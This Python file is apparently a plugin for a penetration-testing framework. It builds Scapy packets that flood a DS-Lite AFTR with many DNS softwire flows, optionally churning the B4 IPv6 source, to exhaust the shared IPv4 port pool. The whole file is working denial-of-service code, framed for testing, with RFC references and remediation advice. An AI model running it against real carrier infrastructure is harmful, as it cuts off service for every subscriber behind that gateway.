"""AFTR port/state exhaustion (survey 5.1).

Root cause: every customer behind one AFTR shares its public IPv4 address(es) and their
~64K ports each, and every outbound flow - including each DNS query to an outside
resolver - holds a NAT binding until timeout (RFC 6333 Sec 4.2). Al-Azzawi & Lencse
(Electronics 2023, Sec 7.2.3) measured two clients sending ~5,000 DNS queries/s exhaust
the AFTR's ports in ~14 s, after which it stops translating new flows for everyone.

This sends many distinct softwire flows (varying the inner source port, each a new
binding) to a resolver through the AFTR. With --churn it also rotates the outer B4 IPv6
address within the subscriber's delegated prefix (RFC 7785 Sec 2 B4 address churn), each
fresh address getting its own port quota - a DoS on the shared pool.
"""
from __future__ import annotations

import random

from scapy.layers.dns import DNS, DNSQR
from scapy.layers.inet import IP, UDP
from scapy.layers.inet6 import IPv6

from ptjanus6.core.context import AttackContext
from ptjanus6.core.plugin import AttackPlugin, PluginOption
from ptjanus6.core import wire


class AFTRExhaust(AttackPlugin):
    id = "dslite-aftr-exhaust"
    name = "DS-Lite AFTR port/state exhaustion"
    category = "dslite"
    aliases = ("aftr-exhaust", "dslite-exhaust")
    description = (
        "Open many softwire DNS/UDP flows through the AFTR (optionally churning the B4 "
        "IPv6 source) to exhaust the shared public-IPv4 port pool for all subscribers."
    )
    survey_ref = "5.1"
    rfc_refs = ("RFC 6333 Sec 4.2", "RFC 6888", "RFC 7785 Sec 2", "RFC 6269 Sec 5.1")
    efficacy = (
        "Only effective where the AFTR shares a limited public-IPv4 port pool across "
        "subscribers without per-subscriber port quotas (RFC 6888) or ingress rate control; a "
        "per-sub quota or ample pool absorbs it."
    )
    severity = "high"
    dangerous = True
    requires_root = True

    def options(self) -> list[PluginOption]:
        return [
            PluginOption("aftr", "AFTR softwire IPv6 address (outer destination)",
                         default="2001:db8:a::1"),
            PluginOption("b4", "our B4 IPv6 address (outer source)", default="2001:db8:b4::2"),
            PluginOption("inner-src", "inner IPv4 source (customer private address)",
                         default="192.168.1.100"),
            PluginOption("resolver", "inner IPv4 destination (outside DNS resolver)",
                         default="8.8.8.8"),
            PluginOption("num", "number of distinct flows (bindings) to open", default=2000,
                         type=int),
            PluginOption("churn", "rotate the B4 IPv6 source across the delegated prefix "
                         "(RFC 7785 address churn)", is_flag=True, default=False),
            PluginOption("delegated-prefix", "subscriber delegated prefix to churn within",
                         default="2001:db8:b400::/56"),
            PluginOption("aftr-mac", "explicit AFTR/next-hop MAC (skips ND resolution)",
                         default=None),
        ]

    def build(self, ctx: AttackContext) -> list:
        src_mac = ctx.src_mac
        aftr = ctx.opt("aftr", "2001:db8:a::1")
        b4 = ctx.opt("b4", "2001:db8:b4::2")
        isrc = ctx.opt("inner-src", "192.168.1.100")
        resolver = ctx.opt("resolver", "8.8.8.8")
        num = max(1, int(ctx.opt("num", 2000)))
        churn = bool(ctx.opt("churn"))
        dprefix = ctx.opt("delegated-prefix", "2001:db8:b400::/56")

        nmac = wire.peer_mac(aftr, ctx.interface,
                             sending=ctx.mode.sends_packets, explicit=ctx.opt("aftr-mac"))
        pkts = []
        for i in range(num):
            outer_src = wire.random_host(dprefix) if churn else b4
            sport = random.randint(1024, 65535)
            inner = (IP(src=isrc, dst=resolver) / UDP(sport=sport, dport=53)
                     / DNS(rd=1, id=random.randint(0, 0xFFFF),
                           qd=DNSQR(qname=f"x{i}.example.com")))
            pkts.append(wire.ether_for(aftr, src_mac, nmac) / IPv6(src=outer_src, dst=aftr) / inner)
        return pkts

    def remediation(self) -> str:
        return (
            "Apply RFC 6888 CGN limits at the AFTR: cap ports/state per subscriber prefix "
            "(RFC 7785 default /56, one softwire per subscriber, rate-limit new B4 "
            "addresses); alert before pool exhaustion (RFC 6333 Sec 6.3)."
        )
